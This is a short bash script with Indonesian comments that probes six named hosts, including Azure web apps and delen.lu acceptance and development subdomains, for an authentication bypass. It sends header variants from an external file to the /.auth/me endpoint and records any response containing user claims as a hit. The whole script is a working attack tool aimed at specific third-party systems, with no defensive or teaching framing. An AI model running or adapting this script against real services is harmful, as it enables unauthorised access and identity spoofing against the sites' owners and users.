#!/usr/bin/env bash
# tembak semua variant, oracle /.auth/me (normalnya []), 2 run, simpan hit
set -u
OUT=${WY_T:-/tmp/delen}/auth; V=$OUT/variants.txt
HITS=$OUT/hits.txt; : > "$HITS"
O="delenredirectall.azurewebsites.net delenlubrowserappprod.azurewebsites.net delenappsimulator.acpt.delen.lu delenappsimulator.dvlp.delen.lu delenchappsimulator.acpt.delen.lu delenchappsimulator.dvlp.delen.lu"

for H in $O; do
  base=$(curl -s -m 15 "https://$H/.auth/me")
  [ "$base" = "[]" ] || { echo "--- $H: /.auth/me bukan [] ($(printf '%s' "$base" | head -c 60))"; continue; }
  echo "=== $H (me=[] bersih)"
  while IFS='|' read -r name hdrs; do
    args=(); IFS=';' read -ra parts <<< "$hdrs"
    for p in "${parts[@]}"; do args+=(-H "$p"); done
    for r in 1 2; do
      b=$(curl -s -m 15 "${args[@]}" "https://$H/.auth/me")
      if printf '%s' "$b" | grep -q user_claims; then
        printf '%s|%s|run%s|%s\n' "$H" "$name" "$r" "$b" >> "$HITS"
        printf '  HIT %s run%s -> %s\n' "$name" "$r" "$(printf '%s' "$b" | head -c 100)"
      elif [ "$b" != "[]" ]; then
        printf '  beda %s run%s -> %s\n' "$name" "$r" "$(printf '%s' "$b" | head -c 80)"
      fi
    done
  done < "$V"
done
echo; echo "total hit: $(wc -l < "$HITS")"
